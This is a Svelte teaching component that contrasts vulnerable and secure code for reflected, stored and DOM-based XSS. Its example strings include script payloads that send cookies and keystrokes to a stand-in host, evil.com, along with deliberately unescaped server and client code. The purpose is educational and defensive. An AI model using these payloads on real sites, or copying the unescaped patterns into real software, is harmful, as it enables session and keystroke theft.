<script lang="ts">
	import { fly, slide } from 'svelte/transition';

	type XssType = 'reflected' | 'stored' | 'dom';
	let activeType: XssType = 'reflected';
	let showDefense = false;

	$: showDefense = false; // reset on tab change

	interface XssVariant {
		id: XssType;
		name: string;
		icon: string;
		tagline: string;
		howItWorks: string;
		steps: string[];
		attackCode: string;
		defenseCode: string;
		defenseNotes: string[];
	}

	const variants: XssVariant[] = [
		{
			id: 'reflected',
			name: 'Reflected XSS',
			icon: '↩️',
			tagline: 'Malicious script injected into the URL and reflected back immediately in the response.',
			howItWorks: 'Attacker crafts a URL containing a script payload. When a victim clicks the link, the server reflects the unsanitized input into the HTML response, and the browser executes it.',
			steps: [
				'Attacker crafts a malicious URL with a script in a query parameter',
				'Victim clicks the link (e.g., sent via email or social media)',
				'Server echoes the parameter value into the HTML without sanitizing',
				'Browser receives the page and executes the injected script',
				'Script steals cookies or performs actions as the victim'
			],
			attackCode: `// Attacker crafts URL:
https://bank.com/search?q=<script>
  fetch('https://evil.com/steal?c=' + document.cookie)
<\/script>

// Vulnerable server code (Node.js):
app.get('/search', (req, res) => {
  res.send(\`<h1>Results for: \${req.query.q}</h1>\`);
  //                           ^^^ unsanitized user input
});`,
			defenseCode: `// 1. Escape HTML output
import { escape } from 'he'; // HTML entity encoder

app.get('/search', (req, res) => {
  const safe = escape(req.query.q);
  res.send(\`<h1>Results for: \${safe}</h1>\`);
});

// 2. Content Security Policy header
Content-Security-Policy: default-src 'self'; script-src 'self'

// 3. Use a templating engine with auto-escaping
// React/Vue/Angular escape by default — never use dangerouslySetInnerHTML`,
			defenseNotes: [
				'Escape all user input before inserting into HTML',
				'Use a framework that auto-escapes (React, Vue, Angular)',
				'Set a strict Content Security Policy (CSP)',
				'Use HttpOnly cookies — injected scripts cannot read them'
			]
		},
		{
			id: 'stored',
			name: 'Stored XSS',
			icon: '💾',
			tagline: 'Malicious script is saved to the database and served to every user who visits the page.',
			howItWorks: 'Attacker submits a payload (e.g., in a comment or profile field) that the server stores. Every visitor who loads the page receives and executes the stored script — no need to trick individual users into clicking a link.',
			steps: [
				'Attacker submits a post/comment/profile containing a script',
				'Server stores the payload in the database without sanitizing',
				'Any user who visits the page loads the page with the stored payload',
				'Browser executes the script in the context of the legitimate site',
				'Script runs for every victim automatically — most dangerous XSS type'
			],
			attackCode: `// Attacker posts a comment:
{
  "body": "<script>setInterval(() => {
    fetch('https://evil.com/keylog?k=' + document.activeElement.value)
  }, 500)<\/script>"
}

// Vulnerable server:
app.post('/comments', async (req, res) => {
  await db.comments.insert({ body: req.body.body });
  // ^^^ stored raw user HTML in database
});

// Vulnerable template:
// <div class="comment">{{{ comment.body }}}</div>
//                       ^^^ triple-braces = unescaped in Handlebars`,
			defenseCode: `// 1. Sanitize on INPUT — strip/escape before storing
import DOMPurify from 'dompurify';

app.post('/comments', async (req, res) => {
  const clean = DOMPurify.sanitize(req.body.body, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p']
  });
  await db.comments.insert({ body: clean });
});

// 2. Escape on OUTPUT — even if stored data is "clean"
// Use {{ comment.body }} (auto-escaped) not {{{ comment.body }}}

// 3. CSP blocks execution of injected scripts as a last line of defense
Content-Security-Policy: script-src 'self' 'nonce-{randomNonce}'`,
			defenseNotes: [
				'Sanitize HTML on the way in (DOMPurify, bleach) AND escape on output',
				'Prefer a whitelist approach — only allow known-safe HTML tags',
				'Never use innerHTML/dangerouslySetInnerHTML with user content',
				'CSP with nonces prevents even stored scripts from executing'
			]
		},
		{
			id: 'dom',
			name: 'DOM-Based XSS',
			icon: '🌐',
			tagline: 'Script injection happens entirely client-side — the server never sees the payload.',
			howItWorks: 'The attack payload never reaches the server. Instead, vulnerable JavaScript reads from a source (e.g., location.hash, URL params) and writes it to a sink (e.g., innerHTML) without sanitizing. The browser executes it.',
			steps: [
				'Page has JavaScript that reads from a source: URL hash, query params, postMessage, localStorage',
				'That value is written to a dangerous sink: innerHTML, eval(), document.write()',
				'Attacker crafts a URL with a payload in the fragment (#) — which is never sent to server',
				'Victim\'s browser runs the page JavaScript, which reads and executes the payload',
				'Server logs show no evidence of attack — harder to detect'
			],
			attackCode: `// Vulnerable client-side code:
// URL: https://app.com/page#<img src=x onerror=alert(1)>

const hash = location.hash.slice(1);       // reads from source
document.getElementById('msg').innerHTML = decodeURIComponent(hash);
//                                ^^^^^^^^ dangerous sink

// Also dangerous sinks:
eval(userInput);
document.write(userInput);
element.outerHTML = userInput;
setTimeout(userInput, 100);  // if userInput is a string`,
			defenseCode: `// 1. Use safe DOM methods instead of innerHTML
const hash = location.hash.slice(1);
document.getElementById('msg').textContent = decodeURIComponent(hash);
//                               ^^^^^^^^^^^ safe — never interprets HTML

// 2. If HTML is required, sanitize first
import DOMPurify from 'dompurify';
element.innerHTML = DOMPurify.sanitize(userInput);

// 3. Avoid dangerous sinks entirely
// ✗ eval(), setTimeout(string), innerHTML, document.write()
// ✓ textContent, createElement, setAttribute (for non-event attrs)

// 4. Use Trusted Types API (modern browsers) to enforce safe sinks
trustedTypes.createPolicy('default', {
  createHTML: (input) => DOMPurify.sanitize(input)
});`,
			defenseNotes: [
				'Never write user-controlled data to innerHTML, eval(), or document.write()',
				'Use textContent or createElement for inserting user content',
				'Sanitize with DOMPurify before any innerHTML assignment',
				'Consider Trusted Types API for zero-trust DOM assignments'
			]
		}
	];

	$: active = variants.find(v => v.id === activeType)!;

	function selectType(type: XssType) {
		activeType = type;
		showDefense = false;
	}
</script>

<div class="space-y-6">
	<!-- Type Tabs -->
	<div class="grid grid-cols-3 gap-2">
		{#each variants as v}
			<button
				on:click={() => selectType(v.id)}
				class="p-3 rounded-lg border text-left transition-all
					{activeType === v.id
						? 'border-red-500/40 bg-red-500/10'
						: 'border-dark-700 bg-dark-800/50 hover:border-dark-600'}"
			>
				<div class="text-xl mb-1">{v.icon}</div>
				<div class="text-sm font-medium {activeType === v.id ? 'text-red-400' : 'text-gray-300'}">{v.name}</div>
			</button>
		{/each}
	</div>

	{#key activeType}
		<div class="space-y-4" in:fly={{ y: 10, duration: 200 }}>
			<!-- Description -->
			<div class="p-4 rounded-lg bg-red-500/5 border border-red-500/20">
				<div class="font-medium text-red-400 mb-1">{active.name}</div>
				<p class="text-sm text-gray-300">{active.tagline}</p>
				<p class="text-sm text-gray-400 mt-2">{active.howItWorks}</p>
			</div>

			<!-- Steps -->
			<div class="space-y-2">
				<div class="text-xs text-gray-500 uppercase tracking-wide">Attack steps:</div>
				{#each active.steps as step, i}
					<div class="flex items-start gap-3" in:fly={{ y: 6, delay: i * 50 }}>
						<div class="w-5 h-5 rounded-full bg-red-500/20 border border-red-500/40 flex items-center justify-center text-xs text-red-400 flex-shrink-0 mt-0.5">{i + 1}</div>
						<p class="text-sm text-gray-400">{step}</p>
					</div>
				{/each}
			</div>

			<!-- Attack / Defense toggle -->
			<div class="flex gap-2">
				<button
					on:click={() => showDefense = false}
					class="px-4 py-2 rounded-lg text-sm font-medium transition-all border
						{!showDefense ? 'bg-red-500/20 text-red-400 border-red-500/30' : 'bg-dark-800/50 text-gray-400 border-dark-700 hover:border-dark-600'}"
				>
					✗ Vulnerable Code
				</button>
				<button
					on:click={() => showDefense = true}
					class="px-4 py-2 rounded-lg text-sm font-medium transition-all border
						{showDefense ? 'bg-accent-green/20 text-accent-green border-accent-green/30' : 'bg-dark-800/50 text-gray-400 border-dark-700 hover:border-dark-600'}"
				>
					✓ Secure Code
				</button>
			</div>

			{#key showDefense}
				<div in:fly={{ y: 8, duration: 200 }}>
					{#if !showDefense}
						<pre class="p-4 rounded-lg bg-dark-900 border border-red-500/20 text-sm text-red-400/90 overflow-x-auto"><code>{active.attackCode}</code></pre>
					{:else}
						<div class="space-y-4">
							<pre class="p-4 rounded-lg bg-dark-900 border border-accent-green/20 text-sm text-accent-green/90 overflow-x-auto"><code>{active.defenseCode}</code></pre>
							<div class="grid grid-cols-1 sm:grid-cols-2 gap-2">
								{#each active.defenseNotes as note, i}
									<div class="flex items-start gap-2 text-xs text-gray-400" in:fly={{ y: 6, delay: i * 40 }}>
										<span class="text-accent-green flex-shrink-0">✓</span>
										<span>{note}</span>
									</div>
								{/each}
							</div>
						</div>
					{/if}
				</div>
			{/key}
		</div>
	{/key}
</div>
